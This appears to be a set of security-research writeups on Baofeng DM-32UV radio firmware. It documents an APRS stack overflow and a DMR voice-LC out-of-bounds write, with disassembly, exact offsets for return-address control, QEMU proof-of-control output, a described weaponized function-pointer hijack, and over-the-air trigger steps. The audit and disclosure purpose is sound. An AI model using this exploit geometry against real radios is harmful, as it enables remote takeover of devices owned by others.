<a id="doc-aprsoverflow-writeups-dm32-aprs-reception-map-md--frame-format-gates-to-satisfy-so-decode-is-reached-from-prior-re"></a>
#### Frame-format gates to satisfy (so decode is reached), from prior RE

DPF ∈ {2,3}; SAP 3; the Info-record markers (`P[0]=0`, `27 7e` at `P[5]`); valid payload CRC-32;
addressed so the data-header dest filter accepts it. These get the frame reassembled and into the text
decoder; the **display gate above** is what then decides whether it shows.

<a id="doc-aprsoverflow-writeups-dm32-aprs-reception-map-md--how-to-confirm-two-complementary-routes"></a>
#### How to confirm (two complementary routes)

1. **Enable the setting** (`0x000389fc` bit 0x40 — the APRS receive/display enable) via the menu or a CPS
   write (same mechanism as the prior channel-byte flip), then transmit a benign short record and watch
   the APRS Info list populate. That proves the format is correct AND unblocks display.
2. **RX monitor firmware** (`CONFIG_PG_RX_MONITOR`, built `build/classic-rxmon`): it captures at
   reassembly (`handlePacket`), i.e. **before** this display gate, so it shows the received packet
   (SAP/DPF/len/bytes) regardless of the setting — the ground-truth check that the frame is received
   correctly, independent of the APRS-display setting.

<a id="doc-aprsoverflow-writeups-dm32-aprs-reception-map-md--open-upstream-link"></a>
#### Open upstream link

What posts the event that routes to `0x0305e10c` (the data-event classifier that labels a received frame
as "text") is the one piece not re-traced here; the RX monitor pins it empirically (if `handlePacket`
fires on our frame, reassembly + classification succeeded and only the display gate remains).


---

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md"></a>
## APRSOverflow/writeups/STOCK_APRS_STACK_OVERFLOW.md

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--stock-dm-32-firmware--aprs-message-stack-buffer-overflow-candidate-rcedos"></a>
### Stock DM-32 firmware — APRS-message stack buffer overflow (candidate RCE/DoS)

**Target:** Baofeng DM-32 / DM-32UV (internal model DP570UV), stock firmware. (The RT-4D is a separate Beken-SoC radio, audited apart — it does NOT share this image.)
**Image analyzed:** `firmware_analysis/DM-32_flash_dump.zip` → `GD25080ETIG.BIN` (1 MB code flash,
XIP-mapped at `0x03000000`). SoC: HR-C7000 class, **C-SKY CK803S** core, uC/OS-III, flat memory,
**no MMU, no stack canary, no NX/W^X** (code is XIP + RAM-resident).
**Class:** CWE-121 stack-based buffer overflow → saved return-address overwrite.
**Reachability:** received-APRS handling path (populates the on-radio "APRS Info" receive list) —
no user interaction beyond the radio being powered on with APRS RX active.
**Confidence:** HIGH on the overflow primitive + the unbounded length (static proof below);
MEDIUM on the exact over-the-air trigger envelope (needs the on-hardware test in §6).

---

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--1-the-vulnerable-copy--addaprsrecord--0x03061fdc"></a>
#### 1. The vulnerable copy — `addAprsRecord` @ `0x03061fdc`

```
03061fdc: push   r4-r11, r15          ; saved regs incl. return addr (r15) pushed FIRST
03061fde: subi   r14, r14, 100        ; 100-byte stack frame
03061fe0: st.w   r0, (r14,0x8)        ; [sp+8]  = arg0  (src pointer)        <- later memcpy SRC
03061fe2: zexth  r1, r1
03061fe4: st.w   r1, (r14,0xc)        ; [sp+0xc] = arg1 (length, 16-bit)     <- later memcpy LEN
  ... NVM record-count housekeeping (count<=50 check, ring shift) ...
030620b4: addi   r4, r14, 16          ; dst = sp+16  (80-byte record in the 100-byte frame)
030620b6: mov    r0, r4
030620b8: ld.w   r1, (r14,0x8)        ; src = arg0
030620ba: ld.w   r2, (r14,0xc)        ; len = arg1  (UNCLAMPED)
030620bc: bsr    0x0002b338           ; memcpy(dst=sp+16, src, len)
```

`0x0002b338` is **memcpy** (verified: `blsz r2,end; loop: ldr.b r12,(r1,r3); str.b r12,(r0,r3);
addi r3,1; cmpne r3,r2; bt loop; rts`). The only comparisons executed before the copy are the
NVM record-count check (`movi r2,50; cmphs r2,r3`) and the ring-shift index — **none bounds `len`**
(`r2` is reloaded fresh from `[sp+0xc]` at `0x30620ba`). Confirmed by scanning `0x3061fdc..0x30620bc`.

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--overflow-geometry-exact"></a>
##### Overflow geometry (exact)
Stack layout high→low: `[saved r4..r15 = 36 B][100-byte frame]`. `dst = sp+16`.
- bytes **> 84** past `dst` run off the frame into saved **r4..r11**;
- byte offset **116..119** of the copy land on **saved r15 (return address)**.

So any `len ≥ 116` overwrites the return address with attacker bytes `msg[116:120]`. With no stack
canary and no NX on this target, that is a control-flow hijack (RCE candidate); a shorter overrun is
a reliable watchdog-reset / lock-up **DoS**.

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--2-where-len-comes-from--and-why-it-can-be-up-to-600"></a>
#### 2. Where `len` comes from — and why it can be up to 600

`addAprsRecord` has exactly **one caller**, `0x03062e88` (inside `0x03062970`, the APRS receive/notify
+ store function):

```
03062e82: lrw    r0, 0x0003ed7a       ; src  = &aprsMsg.data   (global)
03062e84: subi   r3, r0, 2            ; r3   = 0x0003ed78
03062e86: ld.h   r1, (r3,0x0)         ; len  = aprsMsg.len   (u16, UNCLAMPED here)
03062e88: bsr    0x03061fdc           ; addAprsRecord(src, len)
```

`aprsMsg` is a global struct at **`0x0003ed78`**: `{+0 len:u16, +2 data[...], +0x324 word}` — i.e. the
data buffer alone is ~0x322 (≈800) bytes, so it easily holds a message far longer than the 80-byte
record. The length field is set by the APRS decoder and **clamped only to 600**:

```
; decoder @ 0x0305e10c -> sets aprsMsg.len from the 600-byte receive accumulator
0305e130: lrw    r4, 0x0003ed78
0305e132: st.h   r0, (r4,0x0)         ; aprsMsg.len = accumulated length
...
0305e13c: ld.h   r2, (r4,0x0)
0305e13e: movi   r3, 599
0305e142: cmphs  r3, r2               ; if 599 >= len -> keep
0305e144: bt     0x305e14c
0305e146: movi   r3,150; lsli r3,r3,2 ; else len = 600
0305e14a: st.h   r3, (r4,0x0)         ; CLAMP = 600  (never <= record size)
```

The accumulator itself (`appendAprs` @ `0x0302010c`, buffer `0x0003b834`) caps growth at 600:
`addu r0,r2,r0; cmphsi r0,600; bt skip; memcpy(0x3b834+off, src, n)`.

**Net:** the APRS message length that reaches the 80-byte stack record can be anywhere up to **600**.
A received APRS message longer than ~84 bytes overflows; longer than ~116 bytes overwrites the return
address. There is **no clamp to the record size on the entire path** (verified across
`0x3062970..0x3062e88` and inside `0x3061fdc`).

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--3-why-its-no-interaction"></a>
#### 3. Why it's "no interaction"
`addAprsRecord` writes the on-radio **"APRS Info"** received-message list (50 records × 80 bytes in NVM;
the list UI is the `"APRS Info %d/%d"` screen at `0x03061ec4`, getters `0x0306190c`/`0x03061930` reading
`index*80` records via the NVM read primitive `0x0300f71c`). Populating that list is by definition the
**receive** path: a station's APRS message arrives over the air, the firmware decodes it into `aprsMsg`
and calls `addAprsRecord` to store/show it. No keypress is required — only that APRS RX is enabled and
the radio is on/monitoring the channel.

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--4-primitivesaddresses-recovered-symbol-less-image--all-verified-by-reading-the-bodies"></a>
#### 4. Primitives/addresses recovered (symbol-less image — all verified by reading the bodies)
- `memcpy`  = `0x0002b338` (RAM, byte copy loop)   · `memset` = `0x0002b350`
- `strlen`  = `0x0306f81c` (word-at-a-time + tstnbz)
- NVM read  = `0x0300f71c(sel, addr, dst, len)`   · NVM select = `0x0300f594`
- APRS record store = `addAprsRecord 0x03061fdc`   · its only caller = `0x03062970` (@`0x03062e88`)
- APRS msg global = `0x0003ed78` {len:u16, data@+2, @+0x324}  · accumulator = `0x0003b834` (600 B)
- APRS decoder (sets len) = `0x0305e10c`  · appendAprs = `0x0302010c`

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--5-candidates-triaged-and-ruled-out-honest-negative-results"></a>
#### 5. Candidates triaged and RULED OUT (honest negative results)
Of 321 memcpy call-sites in the XIP image: 234 constant-length (safe), 87 non-constant.
- `0x302a250/284/2e0/302/3d2/3ec` — copy `strlen(<rodata constant>)` of firmware strings
  (`0x30ae7xx`) into default records → **factory-default builder, not attacker data. Safe.**
- `0x305c54e` — copies a config byte (≤255) into a 300-byte heap buffer. **Safe.**
- `0x302011e` / `0x3025f08` — bounded (compare on the running offset vs 600 / vs a capacity field).
- `0x3026148` (DMR data assembly struct, len@+0x36c into +75) — bounded by the same struct's
  capacity field; appears TX/assembly-side. **No overflow found; worth a second pass with a decompiler.**
Only the APRS path above survived as an unbounded received-length → fixed-buffer copy.

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--6-on-hardware-confirmation-the-user-has-the-radio--ota-chain"></a>
#### 6. On-hardware confirmation (the user has the radio + OTA chain)
1. Enable APRS receive on the DM-32; park it on the APRS channel.
2. Transmit an APRS message/info field of increasing length (≥ ~90 bytes, then ≥ ~130 bytes) on that
   channel from a second radio / TX chain.
3. Expected: ≥~90 B → corrupted "APRS Info" record / misbehavior; ≥~120 B → **watchdog reboot or lock-up**
   (return-address smash). Controlling bytes `msg[116:120]` sets the fault PC.
4. If a crash is observed, it confirms the overflow; the register state at fault (r15) demonstrates the
   RCE primitive. Report to the vendor (responsible disclosure) with this document.

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--7-caveats-stated-plainly"></a>
#### 7. Caveats (stated plainly)
- Static-only, over a flat/symbol-less objdump. Primitive IDs and the overflow arithmetic are verified
  by reading the actual instruction bodies; the only residual uncertainty is the **maximum length a single
  received APRS message can push into `aprsMsg.len` in practice** (the code CLAMPS at 600 and never at the
  record size — but the bearer's own reassembly MTU must be confirmed to exceed ~84 on the air). The
  600-byte accumulator and ~800-byte message struct strongly indicate it does. §6 settles it definitively.
- The exact APRS bearer (FM/AFSK vs DMR short-data) was not traced to the modem ISR; both are
  no-interaction RX. The record-store and list UI are unambiguously the received-APRS feature.

<a id="doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md--8-tooling-reproducible-in-scratchpad-fw_hunt"></a>
#### 8. Tooling (reproducible, in scratchpad `fw_hunt/`)
`xref.py` (LE-address literal-pool xref finder), `csky.py` (callgraph/func/pattern over the objdump),
`callsites.py` (memcpy call-site length classification), `win.sh` (disasm windows).


---

<a id="doc-aprsoverflow-writeups-stock-exploit-geometry-md"></a>
## APRSOverflow/writeups/STOCK_EXPLOIT_GEOMETRY.md

<a id="doc-aprsoverflow-writeups-stock-exploit-geometry-md--stock-dm-32--exploit-geometry-registerpc-control-confirmed-in-real-qemu"></a>
### Stock DM-32 — exploit geometry (register/PC control), confirmed in real QEMU

Target: stock DM-32 firmware, HR-C7000 / **C-SKY CK803S**, uC/OS-III. No MMU isolation,
no stack canary, no NX/DEP (code runs XIP from flash + RAM; data pages are executable).
Environment: T-Head `qemu-system-cskyv2` (machine `virt`, cpu `ck803`) driven over the gdb
RSP stub (`emu/exploit_geometry.py`). **Pure emulation, no hardware, no RF.**

Addressing fact established here: the CK803S **executes the firmware's native low addresses
identity-mapped at reset** (verified: pc 0x03061fdc steps to 0x03061fde, `push` drops sp by 36,
`subi r14,100` by 100). Only the gdb *debug* memory path needs the sseg alias (0x80000000|phys).
pc is gdb regnum 72.

<a id="doc-aprsoverflow-writeups-stock-exploit-geometry-md--bug-1-aprs-stack-overflow--full-register--pc-control-ground-truth"></a>
#### BUG #1 (APRS stack overflow) — FULL register + PC control, ground-truth

Driver: shim the decoded APRS message straight into the src global (phys 0x3ed7a), stub the
peripheral `bsr` calls (NVM select/read, mutexes) by breakpointing each call site and skipping it,
let the **real memcpy (0x2b338)** perform the overflowing copy, then execute the **real epilogue
`pop r4-r11,r15`** and read the register file. A 120-byte message with distinct 4-byte markers at
message offsets 84,88,…,112 (r4…r11) and 116 (r15).

Result (verbatim, real CK803S core):
```
saved-register area on stack (phys 0x0effdc): 0400dec0 0500dec0 0600dec0 0700dec0
                                              0800dec0 0900dec0 0a00dec0 0b00dec0 0ef03713
== register file AFTER the real pop r4-r11,r15 (ground truth) ==
    r4  = 0xc0de0004   <= attacker-controlled
    r5  = 0xc0de0005   <= attacker-controlled
    r6  = 0xc0de0006   <= attacker-controlled
    r7  = 0xc0de0007   <= attacker-controlled
    r8  = 0xc0de0008   <= attacker-controlled
    r9  = 0xc0de0009   <= attacker-controlled
    r10 = 0xc0de000a   <= attacker-controlled
    r11 = 0xc0de000b   <= attacker-controlled
    pc  = 0x1337f00e   <= RETURN PC attacker-controlled (bit0 masked)
  VERDICT: FULL CONTROL — 8 callee-saved regs + PC set from the received message
== controlled-PC redirect proof ==
    set pc=0x03061fdc, stepi -> pc=0x03061fde  (OK: the hijacked PC fetched & executed real code)
```

Geometry (exact): memcpy dst = sp+16; saved regs at dst+84..dst+119; **message[84:116] → r4..r11,
message[116:120] → return PC.** CK803S masks bit0 of a fetched PC (halfword alignment, like
ARM-Thumb), so a return target is used as `value & ~1`; all 32 bits are attacker-set. First byte of
the return address corrupts at N=117; N≥120 gives a full 4-byte PC. The record copy is length-capped
only to ≤600 (upstream), so a single message also controls the stack well past the frame → a full
ROP chain fits (see STOCK_RCE_ROP.md). This is the high-fidelity confirmation of the mnemonic-interpreter
result in `parser_audit/harness/`.

<a id="doc-aprsoverflow-writeups-stock-exploit-geometry-md--bug-2-voice-lc-accumulation--linear-oob-write-primitive"></a>
#### BUG #2 (voice-LC accumulation) — linear OOB write primitive

Handler 0x030249d4, type-1 branch 0x03024a52: each received type-1 embedded-LC frame does
`memcpy(struct_0x3bfd4 + 90 + offset, rx_bytes, 5)` then `offset += 31`
(`offset` = *(u32*)(struct+0x384), store at 0x03024a74; per-call reset at 0x03024e1a). **No cap.**

Analysis:
- The write destination marches forward 31 bytes per received voice superframe, writing 5
  attacker-controlled bytes each. With offset uncapped and reset only at call-start, a received call
  of K superframes writes at struct+90, +121, +152, … +90+31·K.
- The offset counter lives inside the struct at +0x384 (=900). The march's byte range reaches it at
  k≈26 (90+31·26 = 896, 5-byte write spans 896..900), **but** the `offset+=31` store immediately
  rewrites +0x384..+0x387, so the counter self-heals — there is no counter-hijack escalation.
- The real corruption is the **unbounded linear march past the struct end (~0x3c35c) into adjacent
  globals**: attacker-controlled 5-byte runs every 31 bytes across the BSS/globals that follow, for
  as many type-1 frames as the call lasts.

Primitive class: controlled-content, linearly-advancing-destination OOB write through globals
(5-of-31 byte coverage). Impact: **guaranteed watchdog-reset DoS; plausible RCE** by overwriting a
global function pointer / dispatch entry that falls in a writable window of the swept region.
**Trigger is broader than bug #1** — every received voice superframe, not just data calls — but the
primitive is coarser than bug #1's clean saved-LR control. Caveat: embedded LC is FEC/CRC-gated, so
the crafted frame needs valid FEC (computable, not arbitrary raw bytes). A dynamic LC harness (drive
0x030249d4 over repeated frames) is the recommended next step to pin the first global victim.

<a id="doc-aprsoverflow-writeups-stock-exploit-geometry-md--correction-2026-11-25--bug-2-re-analysis-supersedes-the-section-above"></a>
#### CORRECTION (2026-11-25) — bug #2 re-analysis supersedes the section above
The bug #2 analysis above (site 0x03024a52; "5 bytes every 31"; offset counter "self-heals, no clean
counter-hijack") is SUPERSEDED. Dynamic QEMU work (STOCK_GAP_CLOSURE_2026-11-25.md, emu/lc_arbwrite.py)
shows: the real unbounded write is fn 0x03024fd8 / memcpy 0x03025072 (dst=struct+90+offset, len=received
byte struct[0x3b], offset+=len, NO cap) — contiguous and attacker-length/content-controlled. The offset
counter struct[0x384] at 0x0003c358 is IN the march path; the march overwrites it with attacker bytes and
HIJACKS it -> ARBITRARY WRITE (write-what-where), demonstrated by steering a write to 0x00090000. Bug #2 is
therefore RCE-feasible (no NX/canary), not just DoS.


---

<a id="doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md"></a>
## APRSOverflow/writeups/STOCK_LC_ACCUMULATION_OOB.md

<a id="doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md--stock-dm-32-firmware--voice-lc-type-1-unbounded-global-oob-write-candidate-dos--controlled-write"></a>
### Stock DM-32 firmware — voice-LC "type-1" unbounded global OOB write (candidate DoS / controlled-write)

**Target:** stock DM-32 image `GD25080ETIG.BIN` (C-SKY CK803S, XIP @ 0x03000000, uC/OS-III,
no MMU / no NX). **Class:** CWE-787 out-of-bounds write (BSS/global), unbounded accumulation.
**Reachability:** received DMR voice frames — processed automatically, **no user interaction**.
**Confidence:** HIGH that the accumulation is unbounded (no cap in code); MEDIUM on exploit impact
and on the exact received-frame → "type==1" mapping (FEC/CRC-gated).

<a id="doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md--1-the-accumulation--lc-handler-0x030249d4-type-1-branch-0x03024a52"></a>
#### 1. The accumulation — LC handler `0x030249d4`, type-1 branch `0x03024a52`
The handler reads a 12-byte embedded-LC record from the modem RX buffer and, for records whose
first byte low-nibble == 15, dispatches on `type = byte0 >> 4`:

```
030249f8: addi r4, r14, 8
030249fe: movi r2, 12
03024a00: bsr  0x0300d41c        ; copy 12 bytes from RX buffer 0x160004b0 -> stack
03024a04: ld.b r3, (r4,0x0)
03024a06: andi r4, r3, 15
03024a0a: cmpnei r4, 15 ; bt ...  ; require low-nibble == 0xF
03024a12: st.b (byte0>>4), (struct0x3bfd4, 0x7)   ; type
...
03024a4e: cmpnei r3, 1 ; bt 0x3024a7c             ; type == 1 ?
03024a52: lrw  r4, 0x0003bfd4
03024a5a: ld.w r3, (r4,0x384)    ; offset = struct.0x384
03024a5e: addi r0, r4, 90
03024a62: addu r0, r0, r3        ; dst = struct + 90 + offset
03024a64: addi r1, r14, 13       ; src = received LC bytes
03024a68: movi r2, 5
03024a6a: bsr  0x0002b338        ; memcpy(struct+90+offset, src, 5)
03024a6e: ld.w r3, (r4,0x384)
03024a72: addi r3, 31            ; offset += 31
03024a74: st.w r3, (r4,0x384)    ; NO UPPER BOUND
```

There is **no comparison of `offset` (struct.0x384) against any maximum** before the write
(verified: the only `ld.w (r4,0x384)` in the whole LC region are at `0x3024a5a` and `0x3024a6e`,
neither followed by a bound check). Each received type-1 LC frame writes 5 bytes at
`struct+90 + 31*k` and advances `k`.

<a id="doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md--2-reachability--received-voice-frames-no-interaction"></a>
#### 2. Reachability — received voice frames, no interaction
- `0x0300d41c` copies from the fixed region **`0x160004b0`** (the HR-C7000 modem's received-frame
  buffer) into the stack — i.e. the 12 bytes are **over-the-air data**, so `byte0` (hence `type`)
  is attacker-influenced.
- The LC handler `0x030249d4` has **one caller, `0x0302871c`**, which is the DMR voice-frame
  processor (same function region as the Talker Alias reassembly at `0x3028950`). It runs on each
  received voice superframe. No keypress required — radio on + monitoring.

<a id="doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md--3-impact"></a>
#### 3. Impact
`struct` = global `0x0003bfd4`. Its own control fields live at `+0x384` (the offset, =900),
`+0x38c` (908) and `+0x394` (916), so the struct is ≥ ~917 bytes. Writes land at
`struct+90+31*k`:
- the write reaches the offset field itself (`struct+0x384` = struct+900) at `offset ≈ 810`
  (`k ≈ 26` received type-1 frames), **corrupting the accumulator's own offset counter**;
- beyond that it runs past the struct into whatever global follows `0x0003bfd4`.

Because the 5-byte copy that lands on `struct+0x384` overwrites the offset counter with received
bytes, the **next** destination becomes `struct+90 + (attacker-influenced offset)` — i.e. the bug
can escalate from a fixed-stride overflow to a **more controlled write**. Minimum outcome is global
corruption → malfunction / watchdog-reset DoS; worst case is a controlled OOB write on a
no-MMU/no-NX target. Reset of `offset` happens only on a different LC event (`0x03024e18` zeroes
`+0x384/+0x38c/+0x394`), so a sustained crafted transmission accumulates freely.

<a id="doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md--4-on-hardware-test"></a>
#### 4. On-hardware test
Transmit a crafted DMR voice call to the radio (conducted/attenuated) carrying repeated embedded-LC
frames that map to this handler's `type==1` (first byte `0x1F` in the handler's tagged form), ≥ ~30
in one call. Expect progressive state corruption then a watchdog reboot. Confirm offset growth by the
count of frames to first fault (~26 to hit the control field).

<a id="doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md--5-caveats-honest"></a>
#### 5. Caveats (honest)
- "type==1" requires the received record's first byte low-nibble==15 and high-nibble==1. Whether
  that is the raw LC octet or an internally-tagged value written into `0x160004b0` by an earlier
  decode stage was not fully resolved; either way it is selected by the received frame type, so
  repeated receipt of that frame type drives the accumulation.
- Embedded LC is FEC/CRC-protected, so the crafted frame must carry valid FEC to be accepted.
- Exact severity depends on the global adjacent to `0x0003bfd4` (not mapped here).
Static-only; confirm dynamically (QEMU-CSKY harness or on-hardware).

<a id="doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md--update-2026-11-25--mechanism-correction-supersedes-the-body-above--stock_gap_closure_2026-11-25md"></a>
#### Update (2026-11-25) — MECHANISM CORRECTION (supersedes the body above)  [STOCK_GAP_CLOSURE_2026-11-25.md]
**The body above names the wrong site/mechanism.** `0x03024a52` (handler `0x030249d4`) is a
**fixed-destination** write (`addi r0,r4,90` → struct+90) that merely bumps a counter by 31 — it does not
overflow. The REAL unbounded write is in the type-dispatched received-burst handler **fn `0x03024fd8`**,
memcpy **`0x03025072`**:
```
offset = struct[0x384]                      ; struct = 0x0003bfd4
memcpy(struct + 90 + offset, rx, len)       ; len = struct[0x3b] = a RECEIVED byte (0-255)
offset += len                               ; @0x03025080 — NO cap anywhere in the image (verified)
; variant @0x030250bc sets `offset` itself directly from a received byte
```
- **Contiguous, attacker-length-and-content-controlled, unbounded OOB write** (reassembly overflow, no
  total cap) — NOT "5 bytes every 31". `len` up to 255/frame, content received, offset accumulates with no
  bound over a multi-frame received voice-LC/burst call (burst types 7/8/10/13/14…).
- **First global victim = `0x0003c370`** (central runtime DATA struct, 132 `lrw` refs) once offset exceeds
  the ~917-byte struct → **guaranteed watchdog-reset DoS**.
- **ARBITRARY WRITE (write-what-where) — PROVEN in QEMU** (`emu/lc_arbwrite.py`, `emu/lc_arbwrite_output.txt`):
  the uncapped offset counter `struct[0x384]` sits at **`0x0003c358` — inside the march path**. When the
  contiguous march reaches it, the memcpy overwrites the counter with attacker bytes, so `offset` becomes
  attacker-controlled and the next `dst = struct+90+offset` targets **anywhere**, with attacker content. The
  original "self-heals, no clean counter-hijack" was WRONG — the counter IS the hijack vector. Demo steered a
  write to the arbitrary address `0x00090000`.
- **Guaranteed DoS; RCE control-flow hijack PROVEN** — an arbitrary write on a no-NX/no-stack-canary target
  overwrites a fixed-address function pointer. **WEAPONIZED end-to-end** (`emu/lc_weaponize.py`,
  `STOCK_BUG2_WEAPONIZATION.md`): the write overwrites a real firmware deferred-callback slot
  (`0x0003e174` fn-ptr / `0x0003e178` arg); the background drain `0x03032aa0` calls it via `jsr r3`
  (`0x03032ab6`), yielding `PC=0x1337F00E, r0=0xC0DEA123` on the real core, and — pointed at a real
  register-write routine `0x0301e0c4` (arg 3) — driving HR-C7000 reg `0x160009e5` `0x00→0x8a` (received
  frame → attacker-chosen device-register write via a fixed-address fn-ptr; note `0x160009e5` is an
  audio-codec register, not RF TX — see STOCK_BUG2_WEAPONIZATION.md / radiofoundry hardware map). At least
  as serious as bug #1. The control-flow PoC that was "remaining" is done.


---

<a id="doc-firmware-readme-md"></a>
## Firmware/README.md

<a id="doc-firmware-readme-md--firmware--dm-32uv-stock-032"></a>
### Firmware — DM-32UV stock .032

The firmware binary/disassembly, memory map, hardware spec, the debuglink + fault-handler oracles,
flashing, and the µC/OS-III / CK803S platform notes. Shared foundation for the APRSOverflow and
FrameReassembler work.

Target: Baofeng DM-32UV (DP570UV), C-SKY CK803S, HR-C7000 baseband, µC/OS-III, FD6818 RF,
XIP @ 0x03000000, firmware v1.01.032.

---

<a id="doc-firmware-readme-md--folder-structure"></a>
#### Folder structure
- **`audited_firmware/`** — scope, provenance, and family pointers for the images reverse-engineered
  (`AUDIT_SCOPE.md`). **The vendor firmware images themselves — the stock_032 flash dump / progmem /
  disassembly and the official v1.01.048 — are NOT redistributed here** (Baofeng copyright; the flash dump
  also carries the bench radio's per-unit calibration sector). `AUDIT_SCOPE.md` documents their provenance
  and how to obtain/dump them.
- **`known_vulnerable/`** — which versions are confirmed vulnerable, per-version addresses, and honest
  per-bug status: `VULNERABLE_VERSIONS.md` + `dm32-family-firmware-impact.md` + `IMPACT_MATRIX.md`.
  (Binaries are referenced in `audited_firmware/`, not duplicated.)
- **`modded_stock_debuglink/`** — the modded stock image actually on Radio A: stock .032 + injected
  debuglink (peek/poke/ping). Holds the dbg2 full patched image
  (`dbg2/out/DM32_032_dbg2_c5e2572a_full.bin`), the reproducible patcher, the handler/dbg2 source
  (`handler.c`/`tramp.S`/`link.ld`, `dbg2/src/`), and the design notes. (The clean stock base image it
  patches is not redistributed — see `audited_firmware/AUDIT_SCOPE.md`.)
- **`ram_backtrace_patch/`** — the RAM-only fault-handler register dump (backtrace-like crash capture):
  `RAM_BACKTRACE_NOTES.md` + `dm32-fault-handler-regdump.md`.
- `writeups/`, `tools/`, `memory_notes/` — the remaining platform material (map, gadgets, primitives,
  CPS, flashing, the `stockdbg` host client).

> ⚠️ Tooling caveat: `csky-elf-objdump -m csky` mis-decodes many 32-bit instructions as `.long`.
> **Trust address-literal cross-refs and live peeks over its instruction decode.** (Where the decode
> is clean, as in the text-handler routing, it is usable — but verify on-radio when it matters.)

<a id="doc-firmware-readme-md---platform-facts-validated"></a>
#### ✅ Platform facts (validated)
- **RTOS = Micrium µC/OS-III** (task strings: Idle/Tick/Stat/Timer; app tasks: init, menu, rf, cds,
  gps, sound, usb, psint, …). OS_TCB (HW-confirmed on c5e2572a 2026-12-03): StkPtr@+0, StkLimitPtr@+0x08,
  NamePtr@+0x20, StkBasePtr@+0x24, EntryPtr@+0x28, Prio(byte)@+0x37, StkSize@+0x38. (An earlier claim of
  NamePtr@+0x34 / StkBase@+0x38 / Entry@+0x3c was off by 0x14 — corrected.) Saved context frame is a
  **two-stage** restore: r2-r13@+0x08..+0x34 (so **+0x34 = r13**, NOT the PC), PSR/EPSR@+0x3C/+0x44, and the
  PC-control words are **+0x40 (stage-1) AND +0x48 (stage-2 `rte` EPC; app tasks resume 0x03067ea6)**; EPSR=cr2,
  EPC=cr4. See side-session notes `memory_corruption_primitives.md` / `control_flow_redirection_target_catalog.md`.
- **No MMU / no stack canary / no NX / no ASLR.** RAM stacks live 0x2f000–0x45000.
- **Hardware map** (HR-C7000 / CK803S), incl. the corrected register labels (the "TX registers" in
  early ROP PoCs are actually HR-C7000 audio-codec regs 0x160009c0+; real DMR TX key is the
  0x11000000 modem block): `memory_notes/radiofoundry-dm32-hardware-spec.md`.
- **RF chip = FD6818**; bit-banged 3-wire tune + RSSI recipe: `memory_notes/dm32-fd6818-rf-rx.md`.
- Live memory map of the running .032 image: `writeups/DM32_032_LIVE_TARGET_MAP.md`.

<a id="doc-firmware-readme-md---oracles--live-access-validated"></a>
#### ✅ Oracles & live access (validated)
- **Debuglink patch** (peek/poke/ping) injected into stock .032; ping returns `UCOS-DBG1`; the modded
  image + patcher + handler source + design notes are in **`modded_stock_debuglink/`**; the host client is
  `tools/stockdbg/live.py`. Runs from the idle loop → ping-alive proves idle runs, NOT that the display
  task runs.
- **Fault-handler register-dump** (RAM-installed crash oracle; VBR=0x10000 pokeable; captures
  r0-r15/EPC/EPSR/PSR → `0x43400`): see **`ram_backtrace_patch/`** (`RAM_BACKTRACE_NOTES.md` +
  `dm32-fault-handler-regdump.md`). Catches CPU exceptions only, not task hangs.
- Flashing vs live RAM injection (poke = RAM only; flash needs rfoundry update mode):
  `writeups/FLASHING_VS_LIVE_INJECTION.md`, `memory_notes/dm32-hw-lcd-atwill-reflash.md`,
  `memory_notes/dm32-clean-stock-landing.md`.
- **CPS serial protocol** (codeplug read + the authorized write that flipped the APRS-RX bit):
  `writeups/DM32UV_CPS_PROTOCOL.md`, `memory_notes/dm32uv-cps-serial-protocol.md`.

<a id="doc-firmware-readme-md--exploit-platform-primitives-for-the-two-bugs"></a>
#### Exploit platform primitives (for the two bugs)
- Primitive taxonomy (ROP/JOP/COP/SROP/FSOP, gadget census) mapped to CK803S + the no-canary/no-NX/
  no-ASLR facts: `writeups/EXPLOIT_PRIMITIVES.md`, `writeups/EXPLOIT_PRIMITIVES_UCOS.md`,
  `writeups/DM32_032_GADGET_SCAN.md`, `writeups/STOCK_UCOS_GADGETS.txt`,
  `writeups/STOCK_UCOS_CALLBACKS.txt`, `memory_notes/dm32-exploit-primitives*.md`,
  `memory_notes/dm32-gadget-scan.md`.
- µC/OS-III / CK803S QEMU playground (RTOS-accurate proxy): `memory_notes/ucos3-ck803-playground.md`.
- **Flow-redirection target catalog + HW validation (1:1 QEMU↔hardware, 2026-12-03).** Given a
  write-what-where, *where* to write to steer the PC and *why* each location works — every candidate
  ranked with ASCII memory maps: `writeups/control_flow_redirection_target_catalog.md`. The
  primitive-centric companion (what you can *do*, with the per-primitive QEMU-vs-hardware matrix P6/P8/P9)
  is `writeups/memory_corruption_primitives.md`; the RTOS-object list is
  `writeups/rtos_flow_redirection_targets.md`. Headlines: task-PC control at StkPtr+0x40 **and** +0x48
  (two-stage restore; +0x34 is r13, not the PC); full register control by repointing a TCB StkPtr at a
  fake frame (keep r4/r6 cloned); vector redirect via `VBR[16]` (advance EPC before `rte`). The one
  QEMU↔HW divergence: corrupting `OSTCBCurPtr` is *conditionally* fatal — a fake TCB with a VALID cloned
  StkPtr is 1:1 clean on both, an INVALID sentinel StkPtr faults on hardware only.
  Raw PoC scripts + the hardware/QEMU JSON evidence for P6/P8/P9: `writeups/poc/`.

<a id="doc-firmware-readme-md--bench-note"></a>
#### Bench note
Two physical DM-32UV radios are on the bench (A = debuglink, ID 123, bladeRF; B = clean stock, ID 1,
HackRF), both on ch8 / 145.525 / CC1 / TS1. The port↔radio↔SDR mapping is NOT stable — confirm it per
session (ping both digirigs for `UCOS-DBG1` to find Radio A). See the `dm32-bench-radios` skill.


---

